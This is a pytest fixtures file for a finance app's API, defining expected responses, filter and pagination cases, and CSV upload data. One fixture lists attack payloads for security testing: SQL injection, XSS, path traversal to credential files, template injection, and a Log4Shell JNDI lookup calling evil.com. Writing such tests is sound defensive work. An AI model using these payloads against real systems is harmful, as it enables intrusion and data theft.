"""API response and error test fixtures."""

import pytest


@pytest.fixture
def api_error_responses():
    """Expected API error response structures."""
    return {
        "validation_error": {
            "status_code": 422,
            "detail": [
                {
                    "loc": ["body", "email"],
                    "msg": "field required",
                    "type": "value_error.missing",
                }
            ],
        },
        "authentication_error": {
            "status_code": 401,
            "detail": "Could not validate credentials",
        },
        "authorization_error": {"status_code": 403, "detail": "Not enough permissions"},
        "not_found_error": {"status_code": 404, "detail": "Resource not found"},
        "rate_limit_error": {"status_code": 429, "detail": "Rate limit exceeded"},
    }


@pytest.fixture
def api_success_responses():
    """Expected API success response structures."""
    return {
        "user_registration": {
            "status_code": 201,
            "required_fields": ["id", "email", "created_at"],
        },
        "user_login": {
            "status_code": 200,
            "required_fields": ["access_token", "token_type"],
        },
        "transaction_created": {
            "status_code": 201,
            "required_fields": [
                "id",
                "amount",
                "description",
                "type",
                "category",
                "created_at",
            ],
        },
        "budget_created": {
            "status_code": 201,
            "required_fields": ["id", "category", "amount", "period", "created_at"],
        },
    }


@pytest.fixture
def pagination_params():
    """Pagination parameter test cases."""
    return [
        {"skip": 0, "limit": 10},
        {"skip": 10, "limit": 20},
        {"skip": 0, "limit": 100},
        {"skip": 50, "limit": 25},
    ]


@pytest.fixture
def filter_params():
    """Filter parameter test cases."""
    return {
        "transaction_filters": [
            {"category": "food"},
            {"type": "expense"},
            {"category": "food", "type": "expense"},
            {"min_amount": 10.00},
            {"max_amount": 100.00},
            {"min_amount": 10.00, "max_amount": 100.00},
        ],
        "budget_filters": [
            {"category": "food"},
            {"period": "monthly"},
            {"is_active": True},
        ],
    }


@pytest.fixture
def date_range_params():
    """Date range parameter test cases."""
    return [
        {"start_date": "2024-01-01", "end_date": "2024-01-31"},
        {"start_date": "2024-01-01"},  # Only start date
        {"end_date": "2024-12-31"},  # Only end date
        {},  # No date filters
    ]


@pytest.fixture
def malicious_inputs():
    """Malicious input test cases for security testing."""
    return [
        "'; DROP TABLE users; --",
        "<script>alert('xss')</script>",
        "../../etc/passwd",
        "' OR '1'='1",
        "${jndi:ldap://evil.com/a}",
        "../../../windows/system32/config/sam",
        "{{7*7}}",
        "${7*7}",
        "<%=7*7%>",
        "javascript:alert('xss')",
    ]


@pytest.fixture
def rate_limit_test_config():
    """Rate limiting test configuration."""
    return {
        "login_attempts": 5,
        "api_requests_per_minute": 60,
        "bulk_operations_per_hour": 10,
        "test_intervals": [1, 2, 5, 10],  # seconds
    }


@pytest.fixture
def file_upload_test_data():
    """File upload test data."""
    return {
        "valid_csv_content": """date,amount,description,category
2024-01-01,25.50,Coffee shop,food
2024-01-02,45.00,Gas station,transport
2024-01-03,120.00,Groceries,food""",
        "invalid_csv_content": """invalid,headers,here
not,a,number,food
2024-01-02,45.00,Gas station,transport""",
        "large_csv_content": "\n".join(
            [
                "date,amount,description,category",
                *[
                    f"2024-01-{i:02d},{i*10}.00,Transaction {i},food"
                    for i in range(1, 1001)
                ],
            ]
        ),
        "file_size_limits": {"max_size_mb": 5, "max_rows": 1000},
    }
